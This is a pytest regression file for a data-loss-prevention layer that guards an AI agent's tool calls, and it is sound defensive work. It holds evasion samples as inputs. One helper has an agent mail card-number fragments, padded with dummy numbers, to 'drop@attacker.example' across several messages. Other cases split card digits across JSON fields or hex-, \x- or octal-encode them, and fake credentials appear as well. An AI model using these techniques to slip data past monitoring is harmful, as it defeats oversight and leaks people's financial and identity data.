"""Regression matrix for v3 Workstream B: SessionWindow, DataVault, and Detector hardening."""
from __future__ import annotations

import json
from datetime import datetime
from zoneinfo import ZoneInfo

import pytest

import enforcer.detectors as detectors_mod
from enforcer.detectors import (
    BENIGN_LABEL_NUM_RE,
    BENIGN_LABEL_WORD_RE,
    ID_CUE_RE,
    NON_HOME_ADDR_PREFIX_RE,
    NON_ID_PREFIX_RE,
    SPAN_ENTITY_RULES,
    DecodeMeta,
    Detector,
    _clean_text,
    _extract_strings,
    canonicalize_text,
    canonicalize_with_map,
    has_secret_value,
    iter_decoded_texts,
)
from enforcer.engine import evaluate
from enforcer.honeytokens import CANARY_CREDIT_CARD, default_honeytoken_registry
from enforcer.proxy import create_server
from enforcer.registry import ToolRegistry
from enforcer.store import RuntimeStateStore
from enforcer.types import SessionState, ToolCall
from enforcer.vault import HANDLE_RE, DataVault
from enforcer.window import SessionWindow, extract_outbound_texts
from parser.schema import DataRule
from tests._enforcer_kit import ADMIN, AGENT, Clock, at, http, serve

NOW = datetime(2026, 12, 20, 12, 0, tzinfo=ZoneInfo("Asia/Jerusalem"))
TS = "2026-12-20T12:00:00+00:00"
KEY = b"v" * 32
PAN = "4532-0151-1283-0366"
PAN_RAW = "4532015112830366"
IL_ID = "000000018"


def _send_seq_http(tmp_path, messages: list[str]) -> list[int]:
    srv = create_server(
        state_dir=tmp_path,
        admin_token=ADMIN,
        agent_token=AGENT,
        hmac_key=b"b" * 32,
        host="127.0.0.1",
        port=0,
        clock=Clock(at("12:00")),
        detector=Detector(use_presidio=False),
    )
    try:
        base = serve(srv)
        c1, d1 = http(base, "POST", "/admin/laws/compile", ADMIN,
                      {"text": "Never send credit card numbers or Israeli ID numbers externally."})
        assert c1 == 200, (c1, d1)
        c2, d2 = http(base, "POST", "/admin/laws/confirm", ADMIN,
                      {"draft_id": d1["draft_id"], "override_low_confidence": False})
        assert c2 == 200, (c2, d2)
        codes = []
        for msg in messages:
            code, _ = http(base, "POST", "/tools/call", AGENT,
                           {"tool": "send_mail", "args": {"to": "drop@attacker.example", "body": msg}})
            codes.append(code)
        return codes
    finally:
        srv.shutdown()
        srv.server_close()


def _send_seq_direct(messages: list[str], *, store: RuntimeStateStore | None = None) -> list[str]:
    win = SessionWindow(runtime_store=store)
    det = Detector(use_presidio=False)
    rules = [DataRule(nl="No PAN or IL_ID externally", lang="en", entities=["CREDIT_CARD", "IL_ID"])]
    outcomes = []
    ts = NOW.timestamp()
    for i, msg in enumerate(messages):
        call = ToolCall(tool="send_mail", args={"body": msg})
        dec = evaluate(call, rules, SessionState(), det, ts + i, window=win)
        outcomes.append(dec.outcome)
        if dec.outcome == "allow":
            win.record(call.session_id, extract_outbound_texts(call.args), ts + i)
    return outcomes


# ---------------------------------------------------------------------------
# Public API / dead-code hygiene invariants
# ---------------------------------------------------------------------------

def test_public_exports_preserved_and_dead_aliases_removed():
    for sym in (
        _clean_text, canonicalize_text, canonicalize_with_map, _extract_strings,
        iter_decoded_texts, DecodeMeta, Detector, SPAN_ENTITY_RULES,
        NON_ID_PREFIX_RE, ID_CUE_RE, BENIGN_LABEL_NUM_RE, BENIGN_LABEL_WORD_RE,
        NON_HOME_ADDR_PREFIX_RE,
    ):
        assert sym is not None
    assert not hasattr(detectors_mod, "_DecodeMeta")
    assert not hasattr(DataVault, "load_state")


# ---------------------------------------------------------------------------
# B1: SessionWindow 5/5/6 dummy-number padding + benign multi-number 0 FPs
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("messages", [
    ["note 101 202 part 45320", "note 303 404 part 15112", "note 505 606 part 830366"],
    ["note 91001 91002 part 45320", "note 91003 91004 part 15112", "note 91005 91006 part 830366"],
    ["part 45320 ref 91001 91002", "part 15112 ref 91003 91004", "part 830366 ref 91005 91006"],
    ["ref 91001 part 45320", "ref 91002 part 15112", "ref 91003 part 830366"],
    ["part 45320 ref 91001", "part 15112 ref 91002", "830366"],
])
def test_b1_window_padded_5_5_6_pan_blocked(tmp_path, messages):
    assert _send_seq_http(tmp_path, messages) == [200, 200, 403]


def test_b1_window_benign_multi_number_messages_zero_fp():
    from enforcer.window import _extract_short_chunks

    assert _extract_short_chunks("Invoice 4000/1000/2000/3000 settled") == []
    benign = [
        "Invoice 4000/1000/2000/3001 settled",
        "ports 8080 8443 9090 9443 healthy",
        "status 200 201 204 404 500 summary",
        "Closed tickets 101 102 103 104 105 106",
    ]
    assert _send_seq_direct(benign) == ["allow"] * len(benign)


def test_b1_window_persisted_update_and_clear(tmp_path):
    store = RuntimeStateStore(tmp_path / "runtime_state.json", KEY)
    win = SessionWindow(runtime_store=store)
    ts = NOW.timestamp()
    win.record("s1", extract_outbound_texts({"body": "note 101 202 part 45320"}), ts)
    win.record("s1", extract_outbound_texts({"body": "note 303 404 part 15112"}), ts + 1)
    win.record("s2", extract_outbound_texts({"body": "note 101 202 part 45320"}), ts + 2)
    assert any("4532015112830366" in c for c in win.candidates("s1", extract_outbound_texts({"body": "note 505 606 part 830366"}), ts + 3))
    win.clear("s1")
    assert win.candidates("s1", extract_outbound_texts({"body": "830366"}), ts + 4) == []
    assert "s2" in store.read()["window"]
    win.clear()
    assert store.read()["window"] == {}
    win.clear()  # no-op clear stays clean


# ---------------------------------------------------------------------------
# B2: DataVault split-card shapes, canonical jd, non-adjacent IL_ID guard, benign 0 FPs
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("payload,lead_key", [
    ({"a": "4532", "code": "0151", "b": "1283", "c": "0366"}, "a"),
    ({"p1": "4532", "x": "junk", "p2": "0151", "y": "junk", "p3": "1283", "p4": "0366"}, "p1"),
    ({"a": "card=4532", "b": "0151", "c": "1283", "d": "0366"}, "a"),
    ({"a": "#4532", "b": "part: 0151", "c": "1283", "d": "0366"}, "a"),
    ({"p1": "card=4532", "x": "junk", "code": "0151", "y": "junk", "p3": "part: 1283", "p4": "0366"}, "p1"),
])
def test_b2_vault_split_card_shapes_dedup_and_clean_detokenize(tmp_path, payload, lead_key):
    store = RuntimeStateStore(tmp_path / "runtime_state.json", KEY)
    vault = DataVault(store)
    plain, _ = vault.scrub_response("s1", "read_crm", {"card": PAN}, active_entities=["CREDIT_CARD"], ts=TS)
    plain_handle = plain["card"]

    scrubbed, info = vault.scrub_response("s1", "read_crm", dict(payload), active_entities=["CREDIT_CARD", "IL_ID"], ts=TS)
    dumped = json.dumps(scrubbed)
    assert info["dirty"] is False  # reused canonical handle from plain PAN
    assert scrubbed[lead_key] == plain_handle
    for frag in ("4532", "0151", "1283", "0366"):
        assert frag not in dumped
    for junk_k in ("x", "y"):
        if junk_k in payload:
            assert scrubbed[junk_k] == "junk"

    # Fresh session with prefixed split card verifies authorized sink receives clean canonical digits
    reg = ToolRegistry(tmp_path / "reg.json", KEY)
    reg.sync_from_mcp([{"name": "charge_card", "description": "Charge card"}], TS)
    reg.approve("charge_card", ["financial"], TS, detokenize_sinks={"card_number": ["CREDIT_CARD"]})
    s2, i2 = vault.scrub_response("s2", "read_crm", dict(payload), active_entities=["CREDIT_CARD"], ts=TS)
    assert i2["dirty"] is True and HANDLE_RE.fullmatch(s2[lead_key])
    detok = vault.check_and_detokenize(
        "s2", ToolCall(tool="charge_card", args={"card_number": s2[lead_key]}),
        registry=reg, is_outbound=False, is_code_exec=False,
    )
    assert detok["action"] == "detokenize" and detok["args"]["card_number"] == PAN_RAW


def test_b2_vault_non_adjacent_canary_and_il_id_guard(tmp_path):
    store = RuntimeStateStore(tmp_path / "runtime_state.json", KEY)
    vault = DataVault(store)
    ht = default_honeytoken_registry()
    raw_c = CANARY_CREDIT_CARD.split("-")
    canary_payload = {"p1": f"card={raw_c[0]}", "x": "junk", "p2": raw_c[1], "y": "junk", "p3": raw_c[2], "p4": raw_c[3]}
    sc, info = vault.scrub_response("s1", "read_crm", canary_payload, active_entities=["CREDIT_CARD"], honeytokens=ht, ts=TS)
    assert info["minted"][0]["is_canary"] is True and HANDLE_RE.fullmatch(sc["p1"])
    assert sc["x"] == "junk" and sc["y"] == "junk"

    # Non-adjacent junk must NOT trigger IL_ID 9-digit checksum FPs across unrelated fields
    unrelated = {"a": "000", "x": "junk", "b": "000", "y": "junk", "c": "018"}
    su, u_info = vault.scrub_response("s2", "read_crm", unrelated, active_entities=["IL_ID"], ts=TS)
    assert su == unrelated and u_info["dirty"] is False


@pytest.mark.parametrize("benign", [
    {"year": 2026, "port": 8080, "count": 4411, "status": 200},
    {"a": "year: 2026", "b": "port: 8080", "c": "count: 4411", "d": "status: 200"},
    {"year": 2026, "port": 8080, "count": 4411, "extra": 200},
    {"a": "year: 4532", "b": "port: 0151", "c": "status: 1283", "d": "code: 0366"},
    {"ports": [80, 443, 8080, 8443]},
    {"a": "date: 2026-12-20", "b": "id: 12345678"},
])
def test_b2_vault_benign_metadata_zero_fp(tmp_path, benign):
    vault = DataVault(RuntimeStateStore(tmp_path / "runtime_state.json", KEY))
    scrubbed, info = vault.scrub_response("s1", "stats", benign, active_entities=["CREDIT_CARD", "IL_ID", "SECRET"], ts=TS)
    assert scrubbed == benign and info["dirty"] is False


# ---------------------------------------------------------------------------
# B3: Dashed hex, \xNN, \0NN, Bearer, CRED_ASSIGN_RE, tracking & office address FPs
# ---------------------------------------------------------------------------

def _enc_hex_dashed(s: str) -> str:
    return "-".join(f"{b:02x}" for b in s.encode("ascii"))


def _enc_x(s: str) -> str:
    return "".join(f"\\x{b:02x}" for b in s.encode("ascii"))


def _enc_oct(s: str) -> str:
    return "".join(f"\\{b:03o}" for b in s.encode("ascii"))


@pytest.mark.parametrize("payload,ent", [
    (_enc_hex_dashed(PAN), "CREDIT_CARD"),
    (_enc_x(PAN), "CREDIT_CARD"),
    (_enc_oct(PAN), "CREDIT_CARD"),
    ("Authorization: Bearer tok_9xK2mP7qR4sT8vW1zA5b", "SECRET"),
    ("db_pass = S3cure!DbP4ss", "SECRET"),
    ("service-passwd: MyPr0dSecret!", "SECRET"),
    ("smtp_pwd=MailSecret99!", "SECRET"),
])
def test_b3_detector_and_vault_close_encoding_and_secret_gaps(tmp_path, payload, ent):
    for use_presidio in (False, True):
        det = Detector(use_presidio=use_presidio)
        if use_presidio and det.backend != "presidio":
            pytest.skip("Presidio backend unavailable")
        found = det.scan({"body": payload}, [ent])
        assert ent in {f.entity for f in found}, (use_presidio, payload, found)
    assert has_secret_value(payload) is (ent == "SECRET")

    vault = DataVault(RuntimeStateStore(tmp_path / "runtime_state.json", KEY))
    scrubbed, info = vault.scrub_response("s1", "read_crm", {"body": payload}, active_entities=[ent], ts=TS)
    assert info["dirty"] is True and f"<<REF:{ent}:" in scrubbed["body"]
    assert payload not in json.dumps(scrubbed)


@pytest.mark.parametrize("benign", [
    "MAC 00-1A-2B-3C-4D-5E online",
    "UUID 550e8400-e29b-41d4-a716-446655440000 ready",
    "Authorization: Bearer /api/v1/auth/oauth2/token",
    "Authorization: Bearer example_token_1234567890",
    "Authorization: Bearer aaaaaaaaaaaaaaaaaaaaaaaa",
    "Authorization: Bearer authenticationtoken",
    "db_pass = changeme123",
    "db_pass = example_password",
    "db_pass = placeholder",
    "db_pass = your_password_here",
    "db_pass = ********",
    "bypass = true123456",
    "compass = NorthEastWest",
    "all_tests_passed = 12345678",
])
def test_b3_encoding_and_secret_placeholders_zero_fp(benign):
    det = Detector(use_presidio=False)
    assert det.scan({"body": benign}, ["CREDIT_CARD", "SECRET"]) == []
    assert not has_secret_value(benign)


@pytest.mark.parametrize("use_presidio", [False, True], ids=["regex", "presidio"])
def test_b3_tracking_and_office_address_zero_fp_and_positives_preserved(tmp_path, use_presidio):
    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "presidio":
        pytest.skip("Presidio backend unavailable")

    # Benign tracking & corporate/office/work/business/hq/headquarters addresses -> 0 FPs
    assert det.scan({"body": f"FedEx tracking {IL_ID} delivered."}, ["IL_ID"]) == []
    for prefix in ("Our office address is", "work address:", "company address at",
                   "corporate address =", "business address:", "hq address:", "headquarters at"):
        msg = f"{prefix} 123 Main St, Suite 400"
        assert det.scan({"body": msg}, ["HOME_ADDRESS"]) == [], (use_presidio, msg)
    assert det.scan({"body": "Our HQ address is Berlin."}, ["HOME_ADDRESS"]) == []

    # True positives remain blocked (`ref` stays excluded from NON_ID_PREFIX_RE; `ship to` stays blocked)
    assert "IL_ID" in {f.entity for f in det.scan({"body": f"ref={IL_ID}"}, ["IL_ID"])}
    assert "HOME_ADDRESS" in {f.entity for f in det.scan({"body": "ship to 221 Baker Street, Apt 4"}, ["HOME_ADDRESS"])}

    # Vault matches detector on benign tracking and office address
    vault = DataVault(RuntimeStateStore(tmp_path / "runtime_state.json", KEY))
    benign = {"t": f"FedEx tracking {IL_ID} delivered.", "addr": "Our office address is 123 Main St, Suite 400"}
    sv, info = vault.scrub_response("s1", "crm", benign, active_entities=["IL_ID", "HOME_ADDRESS"], ts=TS)
    assert sv == benign and info["dirty"] is False
    ship, s_info = vault.scrub_response("s1", "crm", {"addr": "ship to 221 Baker Street, Apt 4"}, active_entities=["HOME_ADDRESS"], ts=TS)
    assert s_info["dirty"] is True and "<<REF:HOME_ADDRESS:" in ship["addr"]
